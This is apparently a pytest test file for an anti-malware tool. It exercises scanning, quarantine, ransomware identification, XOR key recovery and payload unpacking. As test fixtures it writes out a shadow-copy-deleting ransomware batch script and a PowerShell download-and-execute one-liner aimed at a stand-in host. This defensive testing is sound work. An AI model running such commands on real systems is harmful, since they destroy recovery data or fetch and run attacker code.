import os
from pathlib import Path

from waregone import ransomware, unpack
from waregone.quarantine import Quarantine
from waregone.scanner import Scanner

# Built at runtime so this source file itself doesn't trip your antivirus.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()


def test_detects_eicar_and_quarantines(tmp_path):
    f = tmp_path / "eicar.com"
    f.write_bytes(EICAR)
    res = Scanner().scan_file(f)
    assert res.verdict == "malicious"
    q = Quarantine(tmp_path / "vault")
    qid = q.add(f, res.reasons, res.sha256)
    assert not f.exists()
    assert EICAR not in (tmp_path / "vault" / f"{qid}.bin").read_bytes()
    q.restore(qid)
    assert f.read_bytes() == EICAR


def test_clean_file(tmp_path):
    f = tmp_path / "notes.txt"
    f.write_text("shopping list: eggs, milk")
    assert Scanner().scan_file(f).verdict == "clean"


def test_ransomware_script_heuristics(tmp_path):
    f = tmp_path / "invoice.pdf.bat"
    f.write_text("vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no\n")
    assert Scanner().scan_file(f).verdict == "malicious"


def test_ransom_id(tmp_path):
    for i in range(3):
        (tmp_path / f"photo{i}.jpg.wncry").write_bytes(os.urandom(64))
    (tmp_path / "@Please_Read_Me@.txt").write_text("Ooops, your files have been encrypted! Wana Decrypt0r")
    out = ransomware.identify(tmp_path)
    assert out["candidates"][0]["family"] == "WannaCry"


def test_xor_recovery_end_to_end(tmp_path):
    key = b"S3cr3tK3y!"
    pdf = b"%PDF-1.7\n" + os.urandom(500)
    png = b"\x89PNG\r\n\x1a\n" + os.urandom(300)
    enc = tmp_path / "enc"
    enc.mkdir()
    (enc / "a.pdf.locked").write_bytes(ransomware.xor_decrypt(pdf, key))
    (enc / "b.png.locked").write_bytes(ransomware.xor_decrypt(png, key))
    recovered = ransomware.recover_xor_key(pdf, (enc / "a.pdf.locked").read_bytes())
    assert recovered == key
    res = ransomware.decrypt_folder(recovered, enc, tmp_path / "out", ".locked")
    assert all(r["status"] == "ok" for r in res)
    assert (tmp_path / "out" / "b.png").read_bytes() == png


def test_xor_recovery_rejects_strong_crypto():
    assert ransomware.recover_xor_key(os.urandom(4096), os.urandom(4096)) is None


def test_unpack_decodes_powershell_and_xor(tmp_path):
    import base64
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')"
    payload = b"powershell -enc " + base64.b64encode(cmd.encode("utf-16le"))
    hidden = bytes(b ^ 0x41 for b in b"MZ This program cannot run http://c2.example cmd.exe")
    f = tmp_path / "s.bin"
    f.write_bytes(payload + b"\n" + hidden)
    rep = unpack.analyze(f)
    assert any("evil.example" in b["decoded"] for b in rep["base64"])
    assert any(c["key"] == "0x41" for c in rep["xor_candidates"])
